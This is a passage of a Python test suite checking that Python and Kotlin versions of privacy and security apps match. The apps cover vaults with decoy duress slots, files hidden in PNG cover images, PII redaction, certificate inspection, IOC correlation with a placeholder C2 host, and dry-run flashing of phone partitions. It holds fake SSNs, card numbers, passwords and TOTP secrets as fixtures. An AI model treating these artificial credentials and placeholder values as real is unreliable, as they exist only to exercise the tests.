        recovery_qr.reconstruct_recovery_uri(shares[:2])


# ---------------------------------------------------------------------------
# 11. Wave 8: KaeruNet CertInspector DER X.509 Parity
# ---------------------------------------------------------------------------

def test_kaerunet_cert_inspector_der_x509_parity_with_kotlin():
    import kaeru_net_core as net

    kt_test = FP_ROOT / "apps" / "KaeruNet" / "core" / "test" / "CertInspectorTest.kt"
    kt_src = kt_test.read_text(encoding="utf-8")
    der_b64_parts = re.findall(r'"([A-Za-z0-9+/=]{20,})"', kt_src.split("val der = Base64")[0])
    der = base64.b64decode("".join(der_b64_parts))

    want_cert_sha = _extract_regex(kt_test, r'assertEq\(info\.certSha256Hex, "([0-9a-f]{64})"')
    want_spki_sha = _extract_regex(kt_test, r'assertEq\(info\.spkiSha256Hex, "([0-9a-f]{64})"')
    want_spki_pin = _extract_regex(kt_test, r'assertEq\(info\.spkiPinB64, "([^"]+)"')
    want_cn = _extract_regex(kt_test, r'assertEq\(info\.subjectCn, "([^"]+)"')
    want_serial = _extract_regex(kt_test, r'assertEq\(info\.serialHex, "([^"]+)"')

    info = net.inspect_x509_cert(der, now_epoch=1798761600)
    assert info.subject_cn == want_cn
    assert info.issuer_cn == want_cn
    assert info.serial_hex == want_serial
    assert info.cert_sha256_hex == want_cert_sha
    assert info.spki_sha256_hex == want_spki_sha
    assert info.spki_pin_b64 == want_spki_pin
    assert info.expired is True and info.weak_signature is True and info.weak_key is True
    assert info.san_dns == ("ryu.example.local", "*.ryu.local")
    assert info.san_ip == ("192.0.2.10",)
    assert len(info.warnings) == 4


# ---------------------------------------------------------------------------
# 12. Wave 8: KaeruVoice PII Auto-Redaction Parity
# ---------------------------------------------------------------------------

def test_kaeruvoice_pii_auto_redaction_parity_with_kotlin():
    import kaeru_voice_core as voice

    kt_test = FP_ROOT / "apps" / "KaeruVoice" / "core" / "test" / "VoiceForensicTest.kt"
    kt_src = kt_test.read_text(encoding="utf-8")
    assert "matchesSharedPythonPiiRedactionVector" in kt_src
    assert 'listOf(RedactSpan(0, 3500, "silence"), RedactSpan(5000, 7000, "silence"))' in kt_src
    assert 'assertEquals(6, res.totalMatches)' in kt_src

    segs = [
        voice.TranscriptSegment(0, 2000, "Call 555-234-5678 or email alice@example.org"),
        voice.TranscriptSegment(1500, 3500, "Meet at 37.7749, -122.4194 with Project Falcon"),
        voice.TranscriptSegment(5000, 7000, "SSN 123-45-6789 card 4111-1111-1111-1111"),
        voice.TranscriptSegment(8000, 9500, "Nothing sensitive here"),
    ]
    res = voice.detect_pii_redaction_spans(segs, keywords=["project falcon"], mode="silence")
    assert res["spans"] == [voice.RedactSpan(0, 3500, "silence"), voice.RedactSpan(5000, 7000, "silence")]
    assert res["counts"] == {"credit_card": 1, "email": 1, "gps": 1, "keyword": 1, "phone": 1, "ssn": 1}
    assert res["total_matches"] == 6
    as_text = str(res)
    for leaked in ("555-234-5678", "alice@example.org", "37.7749", "123-45-6789", "4111-1111-1111-1111", "Falcon"):
        assert leaked not in as_text


# ---------------------------------------------------------------------------
# 13. Wave 8: Live kaeru-usb-linux.sh against make-field-usb-kit.py
# ---------------------------------------------------------------------------

def test_field_usb_kit_live_kaeru_usb_linux_list_verify_dry_run(tmp_path: Path):
    import importlib.util

    sh_bin = shutil.which("sh") or "/bin/sh"
    script = FP_ROOT / "security-modes" / "kaeru-usb-linux.sh"
    kit_spec = importlib.util.spec_from_file_location("make_field_usb_kit_usbsh", FB_ROOT / "make-field-usb-kit.py")
    kit_mod = importlib.util.module_from_spec(kit_spec)
    kit_spec.loader.exec_module(kit_mod)

    bundle = tmp_path / "linux bundle"
    bundle.mkdir(parents=True)
    sums = []
    for img in ("boot.img", "init_boot.img", "vendor_boot.img", "dtbo.img", "vbmeta.img"):
        data = _kit_image(img, "usbsh")
        (bundle / img).write_bytes(data)
        sums.append(f"{hashlib.sha256(data).hexdigest()}  {img}")
    simg = _make_valid_sparse(0x55, 4)
    (bundle / "ryu_linux.simg").write_bytes(simg)
    sums.append(f"{hashlib.sha256(simg).hexdigest()}  ryu_linux.simg")
    (bundle / "SHA256SUMS").write_text("\n".join(sums) + "\n", encoding="utf-8")
    (bundle / "PUBLIC.txt").write_text("Distro: nethunter\nPassword: configured\n", encoding="utf-8")

    # Include space in USB root path to verify safe positional quoting
    usb_root = tmp_path / "usb drive"
    kit_dir = kit_mod.build_kit(usb_root, linux_dir=bundle, label="interop", split_mb=3500)

    fake_root = tmp_path / "fake root"
    by_name = fake_root / "dev" / "block" / "by-name"
    by_name.mkdir(parents=True)
    (by_name / "ryu_linux").write_bytes(b"\x00" * (4 * 4096))
    for p in ("boot_b", "init_boot_b", "vendor_boot_b", "dtbo_b", "vbmeta_b"):
        (by_name / p).write_bytes(b"\x00" * 4096)

    (by_name / "vbmeta_a").write_bytes(_kit_image("vbmeta.img", "android"))

    env = os.environ.copy()
    env["KAERU_PROC_MOUNTS"] = str(tmp_path / "empty.mounts")
    (tmp_path / "empty.mounts").write_text("", encoding="utf-8")

    r_list = subprocess.run([sh_bin, str(script), "--list", "--usb-root", str(usb_root)], env=env, capture_output=True, text=True, check=True)
    assert str(kit_dir) in r_list.stdout

    r_ver = subprocess.run([sh_bin, str(script), "--verify", str(kit_dir)], env=env, capture_output=True, text=True, check=True)
    assert "VERIFY_OK" in r_ver.stdout

    r_dry = subprocess.run(
        [sh_bin, str(script), "--install", str(kit_dir), "--dry-run", "--root", str(fake_root), "--slot-suffix", "_a"],
        env=env, capture_output=True, text=True,
    )
    assert r_dry.returncode == 0, r_dry.stdout + r_dry.stderr
    assert "DRY_RUN=OK" in r_dry.stdout
    assert "active=_a target=_b" in r_dry.stdout

    # Tamper 1 byte -> --verify must fail closed
    raw_img = bytearray((kit_dir / "linux" / "boot.img").read_bytes())
    raw_img[-1] ^= 0x01
    (kit_dir / "linux" / "boot.img").write_bytes(bytes(raw_img))
    r_bad = subprocess.run([sh_bin, str(script), "--verify", str(kit_dir)], env=env, capture_output=True, text=True)
    assert r_bad.returncode != 0


# ---------------------------------------------------------------------------
# 14. Wave 10: KOTP1 Encrypted TOTP Ring Exact Parity
# ---------------------------------------------------------------------------

def test_kotp1_totp_ring_exact_parity_with_kotlin():
    import kaeru_pass_core as pc

    kt_test = FP_ROOT / "apps" / "KaeruPass" / "core" / "test" / "VaultHealthAndTotpRingTest.kt"
    want_sha = _extract_regex(kt_test, r'PYTHON_KOTP1_SHA256 =\s*"([0-9a-f]{64})"')
    salt = bytes.fromhex("00112233445566778899aabbccddeeff")
    nonce = bytes.fromhex("102030405060708090a0b0c0")
    vault = pc.PassVault(
        entries=[
            pc.PassEntry(
                title="Proton",
                totp_uri="otpauth://totp/Proton:ops%40example.com?secret=GEZDGNBVGY3TQOJQ&issuer=Proton&algorithm=SHA256&digits=8&period=60",
            ),
            pc.PassEntry(
                title="GitHub",
                totp_uri="otpauth://totp/GitHub:reaper?secret=JBSWY3DPEHPK3PXP&issuer=GitHub",
            ),
            pc.PassEntry(title="NoTotp", password="pw"),
        ]
    )
    blob = pc.export_totp_ring(vault, "kotp-cross-os-pass", iterations=10_000, salt=salt, nonce=nonce)
    assert len(blob) == 520
    assert hashlib.sha256(blob).hexdigest() == want_sha
    specs = pc.import_totp_ring(blob, "kotp-cross-os-pass")
    assert [s.issuer for s in specs] == ["GitHub", "Proton"]
    with pytest.raises(ValueError):
        pc.import_totp_ring(blob, "wrong-pass")


# ---------------------------------------------------------------------------
# 15. Wave 10: VaultHealthAudit Parity & Zero Plaintext Leak
# ---------------------------------------------------------------------------

def test_vault_health_audit_parity_and_no_plaintext_leak():
    import kaeru_pass_core as pc

    kt_src = (FP_ROOT / "apps" / "KaeruPass" / "core" / "src" / "org" / "froggerpro" / "pass" / "core" / "VaultHealthAudit.kt").read_text(encoding="utf-8")
    assert "WEAK_ENTROPY_BITS = 50.0" in kt_src
    assert "STALE_PASSWORD_DAYS = 180" in kt_src
    assert "HmacSHA256" in kt_src

    now = 1_750_000_000
    vault = pc.PassVault(
        entries=[
            pc.PassEntry(id="e1", title="Bank", password="Reused!Pass99", totp_uri="otpauth://totp/Bank:ops?secret=JBSWY3DPEHPK3PXP&issuer=Bank", updated_utc="2024-01-01T00:00:00Z"),
            pc.PassEntry(id="e2", title="Portal", password="Reused!Pass99", totp_uri="", updated_utc="2025-06-15T00:00:00Z"),
            pc.PassEntry(id="e3", title="Legacy", password="abc123", totp_uri="", updated_utc="2025-06-15T00:00:00Z"),
            pc.PassEntry(id="e4", title="Healthy", password="K9!vX2#pQ8$mL4@zR7&tN1", totp_uri="otpauth://totp/Healthy:ops?secret=GEZDGNBVGY3TQOJQ&issuer=Healthy", updated_utc="2025-06-15T00:00:00Z"),
        ]
    )
    report = pc.audit_vault_health(vault, now_epoch=now)
    assert report["total_entries"] == 4
    assert report["reused_count"] == 2
    assert [m["id"] for m in report["reused_groups"][0]["entries"]] == ["e1", "e2"]
    assert [s["id"] for s in report["stale_entries"]] == ["e1"]
    assert [m["id"] for m in report["missing_totp_entries"]] == ["e3", "e2"]
    assert "Reused!Pass99" not in json.dumps(report)
    assert "abc123" not in json.dumps(report)
    assert "K9!vX2#pQ8$mL4@zR7&tN1" not in json.dumps(report)

    # Confirm exact score parity with live Kotlin VaultHealthAudit if kotlinc is available
    kotlinc = FB_ROOT.parent / "external" / "kotlinc" / "bin" / "kotlinc"
    stdlib = FB_ROOT.parent / "external" / "kotlinc" / "lib" / "kotlin-stdlib.jar"
    if kotlinc.is_file() and stdlib.is_file() and shutil.which("java"):
        import tempfile
        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            driver = tmp / "AuditCheck.kt"
            driver.write_text(
                'import org.froggerpro.pass.core.*\n'
                'fun main() {\n'
                '    val v = PassVault(entries = listOf(\n'
                '        PassEntry(id="e1", title="Bank", password="Reused!Pass99", totpUri="otpauth://totp/Bank:ops?secret=JBSWY3DPEHPK3PXP&issuer=Bank", updatedUtc="2024-01-01T00:00:00Z"),\n'
                '        PassEntry(id="e2", title="Portal", password="Reused!Pass99", totpUri="", updatedUtc="2025-06-15T00:00:00Z"),\n'
                '        PassEntry(id="e3", title="Legacy", password="abc123", totpUri="", updatedUtc="2025-06-15T00:00:00Z"),\n'
                '        PassEntry(id="e4", title="Healthy", password="K9!vX2#pQ8\\$mL4@zR7&tN1", totpUri="otpauth://totp/Healthy:ops?secret=GEZDGNBVGY3TQOJQ&issuer=Healthy", updatedUtc="2025-06-15T00:00:00Z"),\n'
                '    ))\n'
                '    val r = VaultHealthAudit.audit(v, nowEpoch = 1750000000L)\n'
                '    println("${r.score}|${r.rating}|${r.reusedCount}|${r.weakEntries.size}|${r.staleEntries.size}|${r.missingTotpEntries.size}")\n'
                '}\n',
                encoding="utf-8",
            )
            out_dir = tmp / "cls"
            out_dir.mkdir()
            pass_core = FP_ROOT / "apps" / "KaeruPass" / "core" / "src" / "org" / "froggerpro" / "pass" / "core"
            common_yk = FP_ROOT / "apps" / "KaeruCommon" / "src" / "org" / "froggerpro" / "common" / "YubiKeyAccess.kt"
            common_duress = FP_ROOT / "apps" / "KaeruCommon" / "src" / "org" / "froggerpro" / "common" / "KaeruDuressEnvelope.kt"
            kt_files = [str(common_yk), str(common_duress)] + [str(p) for p in sorted(pass_core.glob("*.kt"))] + [str(driver)]
            subprocess.run([str(kotlinc), "-d", str(out_dir), *kt_files], check=True, capture_output=True, text=True)
            res = subprocess.run(["java", "-cp", f"{out_dir}:{stdlib}", "AuditCheckKt"], check=True, capture_output=True, text=True)
            want = f"{report['score']}|{report['rating']}|{report['reused_count']}|{len(report['weak_entries'])}|{len(report['stale_entries'])}|{len(report['missing_totp_entries'])}"
            assert res.stdout.strip() == want


# ---------------------------------------------------------------------------
# 16. Wave 10: Deterministic Burn Sweep Parity & No Title Leak
# ---------------------------------------------------------------------------

def test_burn_sweep_parity_and_no_title_leak():
    import kaeru_notes_core as nc

    kt_src = (FP_ROOT / "apps" / "KaeruNotes" / "core" / "src" / "org" / "froggerpro" / "notes" / "core" / "NotesVault.kt").read_text(encoding="utf-8")
    assert "fun sweepExpiredBurnNotes(" in kt_src
    assert "data class BurnSweepResult(" in kt_src

    keep = nc.new_from_template("quick", "KeepNote", burn_seconds=0)
    expired = nc.new_from_template("incident", "DO-NOT-LEAK-TITLE", burn_seconds=10, now_epoch=1000)
    expired.body = "DO-NOT-LEAK-BODY"
    vault = nc.NotesVault(notes=[keep, expired])
    summary = nc.sweep_expired_burn_notes(vault, now_epoch=1010)
    assert summary == {
        "swept_count": 1,
        "burned_ids": [expired.id],
        "remaining_count": 1,
        "checked_epoch": 1010,
    }
    assert "DO-NOT-LEAK-TITLE" not in json.dumps(summary)
    assert "DO-NOT-LEAK-BODY" not in json.dumps(summary)
    assert [n.id for n in vault.notes] == [keep.id]


# ---------------------------------------------------------------------------
# 17. Wave 12: KCV1 PNG Cover Carrier Exact SHA-256 Parity
# ---------------------------------------------------------------------------

def test_kcv1_png_cover_carrier_exact_parity_with_kotlin():
    import kaeru_drop_core as drop

    kt_test = FP_ROOT / "apps" / "KaeruDrop" / "core" / "test" / "CoverCarrierTest.kt"
    cover_b64 = _extract_regex(kt_test, r'val coverB64 = "([^"]+)"')
    carrier_b64 = _extract_regex(kt_test, r'val carrierB64 = "([^"]+)"')
    want_payload_sha = _extract_regex(kt_test, r'val expectedPayloadSha = "([0-9a-f]{64})"')
    want_carrier_sha = _extract_regex(kt_test, r'val expectedCarrierSha = "([0-9a-f]{64})"')
    assert want_carrier_sha.startswith("6509dde3")

    cover = base64.b64decode(cover_b64)
    expected_carrier = base64.b64decode(carrier_b64)
    payload = b"Ryu KaeruDrop KCV1 PNG cover carrier vector!"
    salt = bytes.fromhex("00112233445566778899aabbccddeeff")
    nonce = bytes.fromhex("102030405060708090a0b0c0")

    packed = drop.pack_cover_png(
        cover,
        payload,
        "kcv1-test-pass",
        filename="secret.txt",
        salt=salt,
        nonce=nonce,
        iterations=10_000,
    )
    assert packed == expected_carrier
    assert hashlib.sha256(packed).hexdigest() == want_carrier_sha

    unpacked = drop.unpack_cover_png(expected_carrier, "kcv1-test-pass")
    assert unpacked.filename == "secret.txt"
    assert unpacked.data == payload
    assert unpacked.payload_sha256 == want_payload_sha
    assert unpacked.cover_sha256 == want_carrier_sha
    assert unpacked.iterations == 10_000


# ---------------------------------------------------------------------------
# 18. Wave 12: KaeruOSINT IocCorrelator Canonical Defanged JSON Parity
# ---------------------------------------------------------------------------

def test_ioc_correlator_canonical_defanged_json_parity_with_kotlin():
    import kaeru_osint_core as osint

    kt_src = FP_ROOT / "apps" / "KaeruOSINT" / "src" / "org" / "froggerpro" / "osint" / "IocCorrelator.kt"
    src_text = kt_src.read_text(encoding="utf-8")
    assert "object IocCorrelator" in src_text
    assert "fun toCanonicalJson(): String" in src_text

    cases = {
        "case-a": (
            "Host 198.51.100.42 url https://c2.bad.example/api "
            "CVE-2025-12345 hash d41d8cd98f00b204e9800998ecf8427e "
            "mac aa-bb-cc-dd-ee-01"
        ),
        "case-b": (
            "Defanged hxxps[://]c2[.]bad[.]example/api and 198[.]51[.]100[.]42 "
            "seen with 203.0.113.9 and CVE-2025-12345"
        ),
        "case-c": "Unique only 192.0.2.5",
    }
    rep = osint.correlate_case_iocs(cases)
    assert rep["case_count"] == 3
    assert rep["overlap_count"] == 4
    py_json = osint.correlation_to_canonical_json(rep)
    py_md = osint.correlation_to_markdown(rep)
    assert "hxxps://c2[.]bad[.]example/api" in py_json
    assert "198[.]51[.]100[.]42" in py_json
    assert "c2[.]bad[.]example" in py_json

    kotlinc = FB_ROOT.parent / "external" / "kotlinc" / "bin" / "kotlinc"
    stdlib = FB_ROOT.parent / "external" / "kotlinc" / "lib" / "kotlin-stdlib.jar"
    if kotlinc.is_file() and stdlib.is_file() and shutil.which("java"):
        import tempfile

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            driver = tmp / "IocCheck.kt"
            driver.write_text(
                'import org.froggerpro.osint.IocCorrelator\n'
                'fun main() {\n'
                '    val cases = linkedMapOf(\n'
                '        "case-a" to "Host 198.51.100.42 url https://c2.bad.example/api CVE-2025-12345 hash d41d8cd98f00b204e9800998ecf8427e mac aa-bb-cc-dd-ee-01",\n'
                '        "case-b" to "Defanged hxxps[://]c2[.]bad[.]example/api and 198[.]51[.]100[.]42 seen with 203.0.113.9 and CVE-2025-12345",\n'
                '        "case-c" to "Unique only 192.0.2.5"\n'
                '    )\n'
                '    val rep = IocCorrelator.correlate(cases)\n'
                '    println(rep.toCanonicalJson())\n'
                '    println("===MD===")\n'
                '    print(rep.toMarkdown())\n'
                '}\n',
                encoding="utf-8",
            )
            out_dir = tmp / "cls"
            out_dir.mkdir()
            subprocess.run([str(kotlinc), "-d", str(out_dir), str(kt_src), str(driver)], check=True, capture_output=True, text=True)
            res = subprocess.run(["java", "-cp", f"{out_dir}:{stdlib}", "IocCheckKt"], check=True, capture_output=True, text=True)
            got_json, got_md = res.stdout.split("\n===MD===\n", 1)
            assert got_json == py_json
            assert got_md == py_md

# 17. Every shared file type, written by the real app code of one OS and opened by the other
# ---------------------------------------------------------------------------

PW, DECOY_PW, ROUNDS = "real-pässword-1", "decoy-password-2", 10_000
TEXT = 'Ryū "quoted" \\ line\nnext 🐸'
OTP = "otpauth://totp/Ry%C5%AB:me?secret=JBSWY3DPEHPK3PXP&issuer=Ry%C5%AB"
HMAC_RESPONSE = bytes(range(1, 21))
PHOTO = b"\xff\xd8\xff\xda\x00\x02\xff\xd9"
DUAL_SLOTS = (("dual", None), ("dual-yk-serial", HMAC_RESPONSE), ("dual-yk-noserial", HMAC_RESPONSE))


@pytest.fixture(scope="module")
def kotlin_vaults(tmp_path_factory):
    """Compile the Android cores with tests/CrossOsVaults.kt and return a runner for it."""
    kotlinc = FB_ROOT.parent / "external" / "kotlinc" / "bin" / "kotlinc"
    stdlib = FB_ROOT.parent / "external" / "kotlinc" / "lib" / "kotlin-stdlib.jar"
    if not (kotlinc.is_file() and stdlib.is_file() and shutil.which("java")):
        pytest.skip("needs external/kotlinc and java")
    apps = FP_ROOT / "apps"
    common = apps / "KaeruCommon" / "src" / "org" / "froggerpro" / "common"
    sources = [common / f"{name}.kt" for name in ("YubiKeyAccess", "KaeruDuressEnvelope", "KaeruQrStream", "KaeruCaseBundle")]
    for app, pkg in (("KaeruPass", "pass"), ("KaeruNotes", "notes"), ("KaeruDrop", "drop"), ("KaeruCamera", "camera")):
        sources += sorted((apps / app / "core" / "src" / "org" / "froggerpro" / pkg / "core").glob("*.kt"))
    out = tmp_path_factory.mktemp("cross-os-vaults")
    env = {**os.environ, "JAVA_OPTS": os.environ.get("JAVA_OPTS", "-Xmx3g")}
    built = subprocess.run([str(kotlinc), "-d", str(out), *map(str, sources), str(FB_ROOT / "tests" / "CrossOsVaults.kt")],
                           env=env, capture_output=True, text=True)
    assert built.returncode == 0, built.stderr[-3000:]

    def run(mode: str, folder: Path) -> None:
        res = subprocess.run(["java", "-cp", f"{out}:{stdlib}", "CrossOsVaultsKt", mode, str(folder)],
                             capture_output=True, text=True)
        assert res.returncode == 0 and "KOTLIN_OK" in res.stdout, res.stderr[-3000:]
    return run


def _cover_png() -> bytes:
    import struct
    import zlib

    def chunk(kind: bytes, data: bytes) -> bytes:
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(b"\0\xff\0\0")) + chunk(b"IEND", b""))


def _vault(kind: str, title: str):
    import kaeru_notes_core as nc
    import kaeru_pass_core as pc
    if kind == "pass":
        return pc.PassVault(entries=[pc.PassEntry(title=title, password=TEXT, totp_uri=OTP)])
    return nc.NotesVault(notes=[nc.NoteEntry(title=title, body=TEXT)])


def _check_vault(kind: str, vault, title: str) -> None:
    (item,) = vault.entries if kind == "pass" else vault.notes
    assert (item.title, item.password if kind == "pass" else item.body) == (title, TEXT)


def test_linux_opens_what_android_writes(kotlin_vaults, tmp_path):
    import kaeru_camera_core as cam
    import kaeru_drop_core as drop
    import kaeru_notes_core as nc
    import kaeru_pass_core as pc

    (tmp_path / "cover.png").write_bytes(_cover_png())
    kotlin_vaults("write", tmp_path)

    def data(name):
        return (tmp_path / name).read_bytes()

    for kind, mod, load in (("pass", pc, pc.decrypt_vault), ("notes", nc, nc.decrypt_notes)):
        opened = pc.decrypt_vault_open if kind == "pass" else nc.decrypt_notes_open
        _check_vault(kind, load(data(f"{kind}-plain"), PW), "real")
        for tag in ("serial", "noserial"):
            _check_vault(kind, load(data(f"{kind}-yk-{tag}"), PW, HMAC_RESPONSE), "real")
        for tag, hmac_response in DUAL_SLOTS:
            blob = data(f"{kind}-{tag}")
            real, decoy = opened(blob, PW, hmac_response), opened(blob, DECOY_PW, hmac_response)
            assert not real.is_duress and decoy.is_duress
            _check_vault(kind, real.vault, "real")
            _check_vault(kind, decoy.vault, "decoy")
    got = qr_stream.decode_stream(data("kqr1").decode().split("\n"), PW)
    assert (got.filename, got.data.decode()) == ("Ryū.txt", TEXT)
    part = qr_stream.load_session(tmp_path / "kqr1-session")
    assert part.received_count == 1 and 2 not in part.missing_indices
    archive = qr_stream.decode_archive_stream(data("kqa1").decode().split("\n"), PW)
    assert [(e.name, e.data) for e in archive] == [("a.txt", TEXT.encode()), ("b.bin", PHOTO)]
    case = cam.verify_forensic_kcase(tmp_path / "camera.kcase", PW, hmac_key=PW, require_hmac=True, iterations=ROUNDS)
    assert case["valid"], case["errors"]
    hidden = drop.unpack_cover_png(data("carrier.png"), PW)
    assert (hidden.filename, hidden.data.decode()) == ("Ryū.txt", TEXT)
    (spec,) = pc.import_totp_ring(data("ring.kotp"), PW)
    assert spec.to_uri() == pc.parse_otpauth(OTP).to_uri()


def test_android_opens_what_linux_writes(kotlin_vaults, tmp_path):
    import kaeru_camera_core as cam
    import kaeru_drop_core as drop
    import kaeru_notes_core as nc
    import kaeru_pass_core as pc

    def out(name, data):
        (tmp_path / name).write_bytes(data)

    for kind in ("pass", "notes"):
        plain, bound, dual = ((pc.encrypt_vault, pc.encrypt_vault_yubikey, pc.encrypt_vault_with_duress) if kind == "pass" else
                              (nc.encrypt_notes, nc.encrypt_notes_yubikey, nc.encrypt_notes_with_duress))
        real, decoy = _vault(kind, "real"), _vault(kind, "decoy")
        out(f"{kind}-plain", plain(real, PW, ROUNDS))
        out(f"{kind}-dual", dual(real, PW, decoy, DECOY_PW, iterations=ROUNDS))
        for tag, serial in (("serial", "12345678"), ("noserial", "")):  # the bind sheet says "serial (optional)"
            header = yk.YubiKeyHeader(serial=serial, slot=2, challenge_hex="ab" * 32, mode="hmac-sha1-composite")
            out(f"{kind}-yk-{tag}", bound(real, PW, header, HMAC_RESPONSE, ROUNDS))
            out(f"{kind}-dual-yk-{tag}", dual(real, PW, decoy, DECOY_PW, iterations=ROUNDS,
                                              yubikey_header=header, hmac_response=HMAC_RESPONSE))
    frames = qr_stream.encode_stream(TEXT.encode(), "Ryū.txt", passphrase=PW, iterations=ROUNDS)
    out("kqr1", "\n".join(reversed(frames)).encode())
    part = qr_stream.StreamReassembler()
    part.add_frame(qr_stream.encode_stream(bytes(900), "part.bin", chunk_bytes=240)[1])
    qr_stream.save_session(part, tmp_path / "kqr1-session")
    out("kqa1", "\n".join(qr_stream.encode_archive_stream([("a.txt", TEXT.encode()), ("b.bin", PHOTO)],
                                                          passphrase=PW, iterations=ROUNDS)).encode())
    cam.pack_forensic_kcase(tmp_path / "camera.kcase", PHOTO, PW, note="Ryū", hmac_key=PW, iterations=ROUNDS)
    out("carrier.png", drop.pack_cover_png(_cover_png(), TEXT.encode(), PW, filename="Ryū.txt", iterations=ROUNDS))
    out("ring.kotp", pc.export_totp_ring([OTP], PW, iterations=ROUNDS))
    kotlin_vaults("read", tmp_path)

    # Android saved the decoy slot of each dual-slot file: the real slot must still open here.
    for kind, opened in (("pass", pc.decrypt_vault_open), ("notes", nc.decrypt_notes_open)):
        for tag, hmac_response in DUAL_SLOTS:
            blob = (tmp_path / f"{kind}-{tag}.saved").read_bytes()
            _check_vault(kind, opened(blob, PW, hmac_response).vault, "real")
            _check_vault(kind, opened(blob, DECOY_PW, hmac_response).vault, "edited")
